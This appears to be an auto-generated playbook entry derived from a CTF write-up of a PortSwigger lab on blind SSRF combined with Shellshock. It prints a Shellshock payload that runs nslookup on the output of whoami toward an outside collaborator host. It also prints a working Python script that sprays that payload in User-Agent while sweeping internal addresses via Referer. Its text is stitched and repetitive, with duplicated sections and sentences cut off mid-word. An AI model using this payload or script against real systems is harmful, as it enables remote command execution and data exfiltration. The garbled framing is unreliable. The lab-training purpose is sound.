# Blind SSRF with Shellshock exploitation

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-84590CB6B3AFB4DA`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/Server-Side-Request-Forgery/SSRF-7/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Server-Side-Request-Forgery/SSRF-7/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Blind SSRF with Shellshock exploitation! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Blind SSRF with Shellshock exploitation! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Blind SSRF with Shellshock exploitation and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Sweep internal IP address & Shellshock exploitation
- Sweep internal IP address & Shellshock exploitation (command 2)

## Tools

burpsuite, python, nslookup

## Phases

### exploitation: Sweep internal IP address & Shellshock exploitation

Now, we can try to test the internal services are vulnerable to Shellshock or not. Shellshock is effectively a Remote Command Execution (RCE) vulnerability in BASH. The vulnerability relies in the fact that BASH incorrectly executes trailing commands when it imports a function definition stored into an environment variable. (From OWASP Shellshock Vulnerability PDF) Armed with above information, we can the following payload to try to exploit Shellshock via blind SSRF in Referer and User-Agent hea

```bash
() { :; }; /usr/bin/nslookup $(whoami).vbal3wg7zfqmnb0l7sp8wngzvq1ip9dy.oastify.com/
```

**Expected:** http://192.168.0.x:8080
...
┌[siunam♥earth]-(~/ctf/Portswigger-Labs/Server-Side-Request-Forgery)-[2023.03.01|19:36:48(HKT)]
└> python3 blind_ssrf_shellshock.py
[+] Sending Shellshock payload...
[+] Payload: () { :; }; /usr/bin/nslookup $(whoami).547vw69hspjwgltv02iipx99o0utij68.oastify.com

### exploitation: Sweep internal IP address & Shellshock exploitation (command 2)

Now, we can try to test the internal services are vulnerable to Shellshock or not. Shellshock is effectively a Remote Command Execution (RCE) vulnerability in BASH. The vulnerability relies in the fact that BASH incorrectly executes trailing commands when it imports a function definition stored into an environment variable. (From OWASP Shellshock Vulnerability PDF) Armed with above information, we can the following payload to try to exploit Shellshock via blind SSRF in Referer and User-Agent hea

```py
#!/usr/bin/env python3

import requests
from threading import Thread
from time import sleep

class Exploit:
    def __init__(self, URL):
        self.URL = URL

    def sendPayload(self, ShellshockPayload, internalIPAddress):
        header = {
            'User-Agent': ShellshockPayload,
            'Referer': internalIPAddress
        }

        requests.get(self.URL, headers=header)

def main():
    URL = 'https://0a59001003ff1aa3c1a521b300450093.web-security-academy.net/product?productId=1'
    exploit = Exploit(URL)

    print('[+] Sending Shellshock payload...')
    ShellshockPayload = "() { :; }; /usr/bin/nslookup $(whoami).547vw69hspjwgltv02iipx99o0utij68.oastify.com"
    print(f'[+] Payload: {ShellshockPayload}')
    for lastOctet in range(1, 255):
        internalIPAddress = f'http://192.168.0.{lastOctet}:8080'
        print(f'[*] Trying IP: {internalIPAddress}', end='\r')

        thread = Thread(target=exploit.sendPayload, args=(ShellshockPayload, internalIPAddress))
        thread.start()
        sleep(0.1)

if __name__ == '__main__':
    main()
```

**Expected:** http://192.168.0.x:8080
...
┌[siunam♥earth]-(~/ctf/Portswigger-Labs/Server-Side-Request-Forgery)-[2023.03.01|19:36:48(HKT)]
└> python3 blind_ssrf_shellshock.py
[+] Sending Shellshock payload...
[+] Payload: () { :; }; /usr/bin/nslookup $(whoami).547vw69hspjwgltv02iipx99o0utij68.oastify.com

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/Server-Side-Request-Forgery/SSRF-7/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Server-Side-Request-Forgery/SSRF-7/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
